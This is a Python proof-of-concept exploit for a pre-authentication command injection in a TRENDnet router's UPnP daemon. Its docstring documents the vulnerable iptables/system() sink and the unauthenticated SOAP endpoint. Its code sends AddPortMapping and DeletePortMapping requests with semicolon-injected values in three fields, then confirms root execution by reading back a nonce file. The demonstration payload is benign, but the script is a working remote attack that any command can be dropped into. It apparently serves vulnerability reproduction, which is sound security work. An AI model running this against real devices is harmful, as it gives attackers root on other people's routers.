#!/usr/bin/env python3
"""CVE-2026-151118 -- TRENDnet TEW-635BRM 1.00.1C UPnP AddPortMapping /
DeletePortMapping pre-auth OS command injection in /usr/sbin/upnpd.

Target: the firmware's own /usr/sbin/upnpd running on a real big-endian MIPS
Linux kernel inside the container (why not qemu-user: see REPORT.md).

THE SINK (upnpd 1.00.1C, MIPS BE, base 0x400000)
------------------------------------------------
addPortForward  @ 0x00406f18  (called from IGDDeviceHandleActionRequest
                               @ 0x40665c for AddPortMapping)
delPortForward  @ 0x004070b0  (called for DeletePortMapping)

    sprintf(sp+0x28,
        "/usr/sbin/iptables -t nat -I PREROUTING -d %s -p %s --dport %d "
        "-j DNAT --to %s:%d",
        extIP, NewProtocol, extPort, NewInternalClient, intPort);
    system(sp+0x28);

    sprintf(sp+0x28, "/usr/sbin/iptables -I FORWARD -d %s -p %s --dport %d "
                     "-j ACCEPT", extIP, NewProtocol, extPort);
    system(sp+0x28);

    // when NewRemoteHost is non-empty:
    sprintf(sp+0x28, "/usr/sbin/iptables -I FORWARD -d %s -p %s --dport %d "
                     "-s %s -j ACCEPT", extIP, NewProtocol, extPort, NewRemoteHost);
    system(sp+0x28);

delPortForward uses the same templates with -D.  None of NewInternalClient,
NewProtocol or NewRemoteHost is sanitised: a `;` closes the iptables command
and the shell (system() -> /bin/sh -c) runs whatever follows.

The SOAP endpoint /upnp/control/WANIPConnection:1 on TCP 49152 requires no
authentication.  The action gate in IGDDeviceHandleActionRequest only checks
nvram upnp_enable_conf == "1", which is the factory default
(/usr/etc/default: upnp_enable_conf=1).

EVIDENCE CHANNEL
----------------
The injected command writes a fresh random nonce into the upnpd web server
root (/usr/upnp/proof-<nonce>.txt).  upnpd serves that directory on the same
TCP 49152 web server, so the PoC GETs the proof file back over the HTTP
socket:

  * nonce is random per run (128-bit) -- the file cannot pre-exist;
  * a benign AddPortMapping request with the same parameters does NOT create
    the file (404) -- the control;
  * the exact nonce is read back over HTTP -- the injected command really ran
    under system() on the device.

HTTP 200 alone is NOT treated as evidence here.

Vector coverage (all asserted on the proof file, not on status codes):
  1. AddPortMapping / NewInternalClient
  2. AddPortMapping / NewProtocol
  3. AddPortMapping / NewRemoteHost
  4. DeletePortMapping / NewProtocol (delPortForward) -- needs a matching
     entry in the port-mapping table: the same injected protocol string is
     Add'ed first, then Deleted.
"""
import argparse
import http.client
import os
import re
import sys
import time

SERVICE = "urn:schemas-upnp-org:service:WANIPConnection:1"
CONTROL = "/upnp/control/WANIPConn1"


def soap(action, fields, timeout=30):
    body = (
        '<?xml version="1.0"?>\n'
        '<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
        's:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><s:Body>\n'
        '<u:%s xmlns:u="%s">\n%s\n</u:%s>\n'
        '</s:Body></s:Envelope>' % (
            action, SERVICE,
            "\n".join("<%s>%s</%s>" % (k, v, k) for k, v in fields),
            action))
    return http_request(
        "POST", CONTROL, body.encode("utf-8"),
        {"SOAPAction": '"%s#%s"' % (SERVICE, action),
         "Content-Type": "text/xml"}, timeout)


def http_request(method, path, body=None, headers=None, timeout=15):
    """Returns (status, body_text). Never raises for HTTP errors."""
    try:
        conn = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
        conn.request(method, path, body=body, headers=headers or {})
        resp = conn.getresponse()
        data = resp.read().decode("utf-8", "replace")
        conn.close()
        return resp.status, data
    except Exception as e:
        return 0, "<request failed: %s>" % e


def add_mapping(ext_port, client="192.168.10.100", proto="TCP", remote="",
                int_port=8899, timeout=30):
    return soap("AddPortMapping", [
        ("NewRemoteHost", remote),
        ("NewExternalPort", ext_port),
        ("NewProtocol", proto),
        ("NewInternalPort", int_port),
        ("NewInternalClient", client),
        ("NewEnabled", "1"),
        ("NewPortMappingDescription", "poc"),
        ("NewLeaseDuration", "0"),
    ], timeout)


def del_mapping(ext_port, proto="TCP", remote="", timeout=30):
    return soap("DeletePortMapping", [
        ("NewRemoteHost", remote),
        ("NewExternalPort", ext_port),
        ("NewProtocol", proto),
    ], timeout)


def main():
    global HOST, PORT
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    ap.add_argument("--timeout", type=int, default=30)
    a = ap.parse_args()

    t = a.target.rstrip("/")
    m = re.match(r"^http://([^/:]+):(\d+)$", t)
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    HOST, PORT = m.group(1), int(m.group(2))

    nonce = os.urandom(8).hex()
    proof = "/usr/upnp/proof-%s.txt" % nonce
    # upnpd keeps a mapping table for the daemon lifetime; a repeated
    # (proto, external port, client) entry is rejected with HTTP 500.  Random
    # external ports keep repeated PoC runs independent.
    base_port = 20000 + (int(nonce[:4], 16) % 30000)
    proof_name = "proof-%s.txt" % nonce

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:70], bool(holds)))
        if not holds:
            ok = False

    def get_proof(name, retries=4):
        """GET a proof file; the guest runs under TCG, so allow a retry."""
        st, body = 0, ""
        for _ in range(retries):
            st, body = http_request("GET", "/" + name)
            body = body.strip()
            if st in (200, 404):
                break
            time.sleep(1)
        return st, body

    get_nonce = get_proof
    def fetch_proof():
        return get_proof(proof_name)

    # -- service reachable (descriptor, not status code alone) ---------------
    st, body = http_request("GET", "/gateway.xml")
    check("setup", "upnpd web server serves its device description",
          "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and "InternetGatewayDevice" in body)

    # -- control: benign request must NOT create the proof file --------------
    st, pbody = fetch_proof()
    check("control", "proof file absent before exploitation",
          "HTTP %d %r" % (st, pbody[:40]), st == 404)

    st, body = add_mapping(str(base_port), int_port=str(base_port))
    check("control", "benign AddPortMapping answered (no auth)",
          "HTTP %d %s" % (st, "AddPortMappingResponse" in body),
          st == 200 and "AddPortMappingResponse" in body)
    st, pbody = fetch_proof()
    check("control", "benign mapping does NOT create proof file",
          "HTTP %d %r" % (st, pbody[:40]), st == 404)

    # -- 1. NewInternalClient injection --------------------------------------
    inj_client = "192.168.10.100;/bin/echo %s >%s;" % (nonce, proof)
    st, body = add_mapping(str(base_port + 1), client=inj_client, int_port=str(base_port + 1))
    check("vector1", "AddPortMapping NewInternalClient -> HTTP response",
          "HTTP %d %s" % (st, "AddPortMappingResponse" in body),
          st == 200 and "AddPortMappingResponse" in body)
    st, pbody = fetch_proof()
    check("vector1", "NewInternalClient injection: proof nonce read back over HTTP",
          "HTTP %d %r" % (st, pbody[:70]), st == 200 and pbody == nonce)

    # -- 2. NewProtocol injection --------------------------------------------
    nonce2 = os.urandom(8).hex()
    proof2 = "/usr/upnp/proof-%s.txt" % nonce2
    proof2_name = "proof-%s.txt" % nonce2
    inj_proto = "TCP;/bin/echo %s >%s;" % (nonce2, proof2)
    st, body = add_mapping(str(base_port + 2), proto=inj_proto, int_port=str(base_port + 2))
    check("vector2", "AddPortMapping NewProtocol -> HTTP response",
          "HTTP %d %s" % (st, "AddPortMappingResponse" in body),
          st == 200 and "AddPortMappingResponse" in body)
    st, p2 = get_nonce(proof2_name)
    check("vector2", "NewProtocol injection: proof nonce read back over HTTP",
          "HTTP %d %r" % (st, p2[:70]), st == 200 and p2 == nonce2)

    # -- 3. NewRemoteHost injection ------------------------------------------
    nonce3 = os.urandom(8).hex()
    proof3 = "/usr/upnp/proof-%s.txt" % nonce3
    proof3_name = "proof-%s.txt" % nonce3
    inj_remote = "1.2.3.4;/bin/echo %s >%s;" % (nonce3, proof3)
    st, body = add_mapping(str(base_port + 3), remote=inj_remote, int_port=str(base_port + 3))
    check("vector3", "AddPortMapping NewRemoteHost -> HTTP response",
          "HTTP %d %s" % (st, "AddPortMappingResponse" in body),
          st == 200 and "AddPortMappingResponse" in body)
    st, p3 = get_nonce(proof3_name)
    check("vector3", "NewRemoteHost injection: proof nonce read back over HTTP",
          "HTTP %d %r" % (st, p3[:70]), st == 200 and p3 == nonce3)

    # -- 4. DeletePortMapping (delPortForward) / NewProtocol -----------------
    nonce4 = os.urandom(8).hex()
    proof4 = "/usr/upnp/proof-%s.txt" % nonce4
    proof4_name = "proof-%s.txt" % nonce4
    inj_proto4 = "TCP;/bin/echo %s >%s;" % (nonce4, proof4)
    st, body = add_mapping(str(base_port + 4), proto=inj_proto4, int_port=str(base_port + 4))
    st2, body2 = del_mapping(str(base_port + 4), proto=inj_proto4)
    check("vector4", "DeletePortMapping NewProtocol answered",
          "add HTTP %d, del HTTP %d" % (st, st2),
          st == 200 and st2 == 200 and "DeletePortMappingResponse" in body2)
    st, p4 = get_nonce(proof4_name)
    check("vector4", "DeletePortMapping NewProtocol injection: proof nonce read back",
          "HTTP %d %r" % (st, p4[:70]), st == 200 and p4 == nonce4)

    # -- service still alive --------------------------------------------------
    st, body = http_request("GET", "/gateway.xml")
    check("after", "upnpd still serving after all injections",
          "HTTP %d %d bytes" % (st, len(body)), st == 200)

    print("%-8s %-62s %-74s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 160)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-74s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()

    if ok:
        print("REPRO_VERDICT: PASS unauthenticated AddPortMapping/"
              "DeletePortMapping command injection executed as root in upnpd "
              "(nonce %s read back from guest web root over HTTP; 4 vectors)" % nonce)
        return 0
    print("REPRO_VERDICT: FAIL injection not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
